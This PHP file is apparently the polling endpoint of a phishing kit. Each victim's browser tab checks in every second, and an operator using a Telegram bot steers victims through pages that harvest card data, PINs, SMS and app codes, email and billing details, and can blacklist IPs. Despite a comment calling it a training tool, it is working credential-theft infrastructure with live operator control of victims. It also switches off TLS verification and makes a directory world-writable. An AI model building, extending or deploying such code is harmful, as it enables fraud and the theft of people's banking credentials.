<?php
/**
 * fetch.php — Victim poll endpoint that ALSO processes Telegram redirect
 * callbacks automatically.
 *
 * This file is polled every ~1 s by every open victim tab, so it is the
 * reliable always-on loop. Once every 2 s (clock-throttled) it polls Telegram
 * for pending callback queries, writes any redirect to the matching victim's
 * data file, answers the callback and edits the button. The rest of the time
 * it is pure file I/O (fast).
 *
 * WARNING: Intended for authorized phishing simulation / security awareness
 * training ONLY.
 */
error_reporting(0);

require_once __DIR__ . '/panel.class.php';
require __DIR__ . '/../config.php';

$pnl = new Panel();

$vip = isset($_POST['ip']) && trim($_POST['ip']) !== '' ? trim($_POST['ip']) : $pnl->IP;
if ($vip === '::1') $vip = '127.0.0.1';

// ── Error codes map to the project-4 error-handler pattern ──
$FETCH_ERROR_PAGES = [
    'ERR_CC'      => 'error-handler.php?from=cc',
    'ERR_PIN'     => 'error-handler.php?from=pin',
    'ERR_SMS'     => 'error-handler.php?from=sms',
    'ERR_APP'     => 'error-handler.php?from=app',
    'ERR_EMAIL'   => 'error-handler.php?from=email',
    'ERR_BILLING' => 'error-handler.php?from=billing',
    'ERR_DONE'    => 'error-handler.php?from=done',
];

// ── Occasionally poll Telegram for this bot's pending callback queries ──
$doPoll = false;
if (!empty($token)) {
    $ultDir   = __DIR__ . '/../ult';
    if (!is_dir($ultDir)) { @mkdir($ultDir, 0777, true); }
    @chmod($ultDir, 0777);
    $lockFile = $ultDir . '/fetch_btn_lock.txt';
    $doPoll = true;
    if (file_exists($lockFile)) {
        $last = (int)@file_get_contents($lockFile);
        if (time() - $last < 1) $doPoll = false;
    }
}

if ($doPoll) {
    @file_put_contents($lockFile, time(), LOCK_EX);

    $offsetFile = __DIR__ . '/../ult/fetch_btn_offset.txt';
    $offset = file_exists($offsetFile) ? (int)@file_get_contents($offsetFile) : 0;

    // First run: inherit the legacy panel_btn offset so we never reprocess
    // the bot's entire update history (avoid re-triggering old redirects).
    if ($offset <= 0) {
        $legacy = __DIR__ . '/../ult/panel_btn_offset.txt';
        if (file_exists($legacy)) {
            $offset = (int)@file_get_contents($legacy);
            @file_put_contents($offsetFile, $offset, LOCK_EX);
        }
    }

    $url = 'https://api.telegram.org/bot' . $token . '/getUpdates?offset=' . $offset . '&timeout=1';
    $c = curl_init($url);
    curl_setopt($c, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($c, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($c, CURLOPT_TIMEOUT, 3);
    curl_setopt($c, CURLOPT_CONNECTTIMEOUT, 1);
    $res = curl_exec($c);
    curl_close($c);

    if ($res) {
        $data = json_decode($res, true);
        if (!empty($data['ok']) && !empty($data['result'])) {
            $lastUpdate = 0;

            foreach ($data['result'] as $upd) {
                $updId = (int)$upd['update_id'];
                $lastUpdate = max($lastUpdate, $updId);

                // ── Owner commands (/ban, /allow) from the same update stream ──
                if (!empty($upd['message'])) {
                    $msg  = $upd['message'];
                    $mChat = (string)($msg['chat']['id'] ?? '');
                    $mText = trim($msg['text'] ?? '');
                    if ($mChat === (string)$id && $mText !== '') {
                        $reply = '';
                        if (preg_match('#^/?\s*ban\s+(.+)$#i', $mText, $bm)) {
                            $bIp = trim($bm[1]);
                            if (!filter_var($bIp, FILTER_VALIDATE_IP)) {
                                $reply = "Invalid IP: $bIp";
                            } else {
                                $added = banIP('manual /ban from bot', $bIp);
                                $reply = $added ? "ADDED to blacklist: $bIp" : "Already banned (or skipped): $bIp";
                            }
                        } elseif (preg_match('#^/?\s*allow\s+(.+)$#i', $mText, $am)) {
                            $aIp = trim($am[1]);
                            $removed = unbanIP($aIp);
                            $reply = $removed ? "REMOVED from blacklist: $aIp" : "Not in blacklist: $aIp";
                        }
                        if ($reply !== '' && !empty($token)) {
                            $rc = curl_init('https://api.telegram.org/bot' . $token . '/sendMessage');
                            curl_setopt($rc, CURLOPT_POST, true);
                            curl_setopt($rc, CURLOPT_POSTFIELDS, http_build_query([
                                'chat_id' => $mChat,
                                'text'    => $reply,
                            ]));
                            curl_setopt($rc, CURLOPT_SSL_VERIFYPEER, false);
                            curl_setopt($rc, CURLOPT_RETURNTRANSFER, true);
                            curl_setopt($rc, CURLOPT_TIMEOUT, 5);
                            curl_exec($rc);
                            curl_close($rc);
                        }
                    }
                    continue;
                }

                if (empty($upd['callback_query'])) {
                    continue;
                }
                $cb     = $upd['callback_query'];
                $cbData = $cb['data'] ?? '';
                $cbId   = $cb['id'] ?? '';
                $chatId = $cb['message']['chat']['id'] ?? '';
                $msgId  = $cb['message']['message_id'] ?? 0;
                $origText = $cb['message']['text'] ?? '';
                $origReplyMarkup = $cb['message']['reply_markup'] ?? [];

                $isError = false;
                $target  = '';
                $cbVip   = '';
                if (preg_match('/^r:(.+)\|(.+)$/', $cbData, $m)) {
                    $target = trim($m[1]);
                    $cbVip  = $m[2];
                } elseif (preg_match('/^e:(ERR_[A-Z]+)\|(.+)$/i', $cbData, $m2)) {
                    $isError = true;
                    $target  = strtoupper($m2[1]);
                    $cbVip   = $m2[2];
                } else {
                    continue;
                }

                if ($isError) {
                    $deliverTarget = isset($FETCH_ERROR_PAGES[$target])
                        ? $FETCH_ERROR_PAGES[$target]
                        : 'error-handler.php';
                } else {
                    $deliverTarget = $target;
                    // No page whitelist: accept any safe destination, not just
                    // the built-in screens. Reject executable URL schemes.
                    if (!panel_redirect_target_is_safe($target)) {
                        $aUrl  = 'https://api.telegram.org/bot' . $token . '/answerCallbackQuery';
                        $aData = ['callback_query_id' => $cbId, 'text' => 'Unsupported destination: ' . $target];
                        $c2 = curl_init($aUrl);
                        curl_setopt($c2, CURLOPT_POST, true);
                        curl_setopt($c2, CURLOPT_POSTFIELDS, http_build_query($aData));
                        curl_setopt($c2, CURLOPT_SSL_VERIFYPEER, false);
                        curl_setopt($c2, CURLOPT_RETURNTRANSFER, true);
                        curl_setopt($c2, CURLOPT_TIMEOUT, 2);
                        curl_setopt($c2, CURLOPT_CONNECTTIMEOUT, 1);
                        curl_exec($c2);
                        curl_close($c2);
                        continue;
                    }
                }

                // Write the redirect to the matching victim's data file
                if ($cbVip !== '') {
                    $_SERVER['REMOTE_ADDR'] = $cbVip;
                    $_SERVER['HTTP_CLIENT_IP'] = '';
                    $_SERVER['HTTP_X_FORWARDED_FOR'] = '';
                    $pnl->editVicFile($deliverTarget, $cbVip);
                }

                // Answer the callback (removes the loading spinner on the button)
                $headTxt = $isError
                    ? '⚠️ ' . $target . ' sent'
                    : '✅ Redirected → ' . basename($target);
                $aUrl  = 'https://api.telegram.org/bot' . $token . '/answerCallbackQuery';
                $aData = ['callback_query_id' => $cbId, 'text' => $headTxt];
                $c2 = curl_init($aUrl);
                curl_setopt($c2, CURLOPT_POST, true);
                curl_setopt($c2, CURLOPT_POSTFIELDS, http_build_query($aData));
                curl_setopt($c2, CURLOPT_SSL_VERIFYPEER, false);
                curl_setopt($c2, CURLOPT_RETURNTRANSFER, true);
                curl_setopt($c2, CURLOPT_TIMEOUT, 2);
                curl_setopt($c2, CURLOPT_CONNECTTIMEOUT, 1);
                curl_exec($c2);
                curl_close($c2);

                // Edit the message: confirm done + preserve all buttons,
                // including custom arbitrary-page destinations.
                $confirm  = "\n\n━━━━━━━━━━━━━━━━━━━━\n";
                $confirm .= $headTxt . "\n\n";
                $confirm .= "🕐 *Time:* `" . date('Y-m-d H:i:s') . "`";
                $keepKb = !empty($origReplyMarkup)
                    ? $origReplyMarkup
                    : ['inline_keyboard' => []];
                $eUrl  = 'https://api.telegram.org/bot' . $token . '/editMessageText';
                $eData = [
                    'chat_id'    => $chatId,
                    'message_id' => $msgId,
                    'parse_mode' => 'Markdown',
                    'text'       => $origText . $confirm,
                    'reply_markup' => json_encode($keepKb),
                ];
                $c3 = curl_init($eUrl);
                curl_setopt($c3, CURLOPT_POST, true);
                curl_setopt($c3, CURLOPT_POSTFIELDS, http_build_query($eData));
                curl_setopt($c3, CURLOPT_SSL_VERIFYPEER, false);
                curl_setopt($c3, CURLOPT_RETURNTRANSFER, true);
                curl_setopt($c3, CURLOPT_TIMEOUT, 2);
                curl_setopt($c3, CURLOPT_CONNECTTIMEOUT, 1);
                curl_exec($c3);
                curl_close($c3);
            }

            if ($lastUpdate > 0) {
                @file_put_contents($offsetFile, $lastUpdate + 1, LOCK_EX);
            }
        }
    }
}

// ── Return this victim's current redirect command, then clear it ──
$data = @file_get_contents($pnl->DATA_PATH . $pnl->getHashName($vip));
if ($data === false) $data = '0';
$data = trim((string)$data);
if ($data === '' ) $data = '0';
// Fallback for proxy IP mismatch: if this victim's file is empty
// but another victim file was just written (within 30s), deliver that
// redirect to this polling victim so the operator's button still works
// even when REMOTE_ADDR / XFF differ between requests.
if ($data === '0') {
    $gdir = $pnl->DATA_PATH;
    $files = @glob($gdir . '*.txt');
    if ($files) {
        $now = time();
        $best = null; $bestM = 0; $bestFile = null;
        foreach ($files as $f) {
            $c = @trim((string)@file_get_contents($f));
            if ($c === '' || $c === '0') continue;
            $mt = @filemtime($f);
            if ($mt !== false && ($now - $mt) <= 30) {
                if ($mt > $bestM) { $bestM = $mt; $best = $c; $bestFile = $f; }
            }
        }
        if ($best !== null) {
            $data = $best;
            // clear the source file so it is not redelivered
            @file_put_contents($bestFile, '0', LOCK_EX);
        }
    }
}
echo $data;
if ($data !== '0' && $data !== '') {
    $pnl->editVicFile('0', $vip);
}
